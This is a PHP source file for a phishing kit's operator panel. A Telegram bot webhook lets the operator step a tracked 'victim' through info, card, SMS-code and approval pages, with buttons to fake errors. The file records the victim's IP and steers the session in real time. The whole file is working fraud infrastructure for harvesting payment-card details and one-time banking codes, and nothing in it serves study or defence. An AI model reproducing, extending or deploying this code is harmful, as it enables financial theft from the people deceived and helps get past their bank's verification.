<?php
require_once __DIR__ . '/../send/config.php';

function state_file(): string { return __DIR__ . '/state.json'; }

function state_get(): array {
    $f = state_file();
    if (!is_file($f)) return ['step'=>'wait','err'=>null,'ip'=>'','last_seen'=>0];
    $j = json_decode((string)file_get_contents($f), true);
    return is_array($j) ? $j : ['step'=>'wait','err'=>null,'ip'=>'','last_seen'=>0];
}

function state_set(string $step, ?string $err = null, ?string $ip = null): void {
    $f   = state_file();
    $cur = is_file($f) ? (json_decode((string)file_get_contents($f), true) ?: []) : [];
    $now = time();
    $data = json_encode([
        'step'      => $step,
        'err'       => $err,
        'ip'        => $ip ?? ($cur['ip'] ?? ''),
        'last_seen' => $now,
    ]);
    @file_put_contents($f, $data);
    @file_put_contents(__DIR__.'/visits.log',
        date('Y-m-d H:i:s', $now)." | step=$step | err=".($err??'-')." | ip=".($ip??'-')."\n",
        FILE_APPEND);
}

function tg_api(string $method, array $params = []): array {
    if (!BOT_TOKEN) return ['ok'=>false];
    $url = 'https://api.telegram.org/bot'.BOT_TOKEN.'/'.$method;
    $ch  = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query($params),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 10,
    ]);
    $res = curl_exec($ch);
    curl_close($ch);
    return json_decode((string)$res, true) ?: ['ok'=>false];
}

function tg_send(string $text, ?array $kb = null): void {
    $target = defined('ADMIN_ID') && ADMIN_ID ? ADMIN_ID : CHANNEL_ID;
    if (!$target) return;
    $p = ['chat_id'=>$target, 'text'=>$text, 'parse_mode'=>'HTML'];
    if ($kb) $p['reply_markup'] = json_encode($kb);
    tg_api('sendMessage', $p);
}

function tg_kb(): array {
    return ['inline_keyboard' => [
        [['text'=>'📄 Info','callback_data'=>'info'],   ['text'=>'💳 Card','callback_data'=>'card']],
        [['text'=>'❌ Card Err','callback_data'=>'err_card'], ['text'=>'📱 SMS','callback_data'=>'sms']],
        [['text'=>'❌ SMS Err','callback_data'=>'err_sms'],  ['text'=>'✅ Approval','callback_data'=>'approval']],
        [['text'=>'❌ Approval Err','callback_data'=>'err_approval'], ['text'=>'⏳ Wait','callback_data'=>'wait']],
    ]];
}

function panel_link(): string {
    $s = state_get();
    $ip = $s['ip'] ?? '';
    $base = rtrim(BASE_URL, '/');
    return $base . '/panel/panel.php?ip=' . urlencode($ip);
}

/* 1) Victim reporting */
if (($_GET['action'] ?? '') === 'report') {
    $ip = $_GET['ip'] ?? ($_SERVER['REMOTE_ADDR'] ?? '');
    if ($ip !== '') {
        $s = state_get();
        state_set($s['step'] ?? 'wait', $s['err'] ?? null, $ip);
    }
    header('Content-Type: application/json');
    echo json_encode(['ok'=>true, 'ip'=>$ip]);
    exit;
}

/* 2) Telegram webhook */
$update = json_decode((string)file_get_contents('php://input'), true);

if (($update['message']['text'] ?? '') === '/start') {
    tg_send("🎮 Control Panel\n🔗 " . panel_link(), tg_kb());
    exit;
}

if (isset($update['callback_query'])) {
    $data   = $update['callback_query']['data'];
    $id     = $update['callback_query']['id'];
    $chatId = $update['callback_query']['message']['chat']['id'] ?? null;

    $allowed = [(string)ADMIN_ID];
    if (defined('CHANNEL_ID') && CHANNEL_ID) $allowed[] = (string)CHANNEL_ID;

    if ($chatId !== null && !in_array((string)$chatId, $allowed, true)) {
        tg_api('answerCallbackQuery', ['callback_query_id'=>$id, 'text'=>'⛔ Forbidden']);
        exit;
    }

    $map = [
        'info'         => ['info', null, '➡️ Info'],
        'card'         => ['card', null, '➡️ Card'],
        'sms'          => ['sms',  null, '➡️ SMS'],
        'approval'     => ['approval', null, '➡️ Approval'],
        'wait'         => ['wait', null, '⏳ Wait'],
        'err_card'     => ['card', 'card', '❌ Card Err'],
        'err_sms'      => ['sms',  'sms',  '❌ SMS Err'],
        'err_approval' => ['approval', 'approval', '❌ Approval Err'],
    ];

    if (!isset($map[$data])) {
        tg_api('answerCallbackQuery', ['callback_query_id'=>$id, 'text'=>'Unknown']);
        exit;
    }

    [$step, $err, $label] = $map[$data];
    state_set($step, $err);

    tg_send($label . "\n🔗 " . panel_link(), tg_kb());
    tg_api('answerCallbackQuery', ['callback_query_id'=>$id, 'text'=>$label]);
    exit;
}

/* 3) Panel link */
$chat = $_GET['chat'] ?? '';
$allowed = [(string)ADMIN_ID];
if (defined('CHANNEL_ID') && CHANNEL_ID) $allowed[] = (string)CHANNEL_ID;

if (in_array((string)$chat, $allowed, true)) {
    $s  = state_get();
    $ip = $s['ip'] ?? '';
    if ($ip !== '') {
        header('Location: ' . rtrim(BASE_URL, '/') . '/panel/panel.php?ip=' . urlencode($ip));
        exit;
    }
    echo '<h2>No victim IP yet</h2>';
    exit;
}

echo '<h2>Forbidden</h2>';
exit;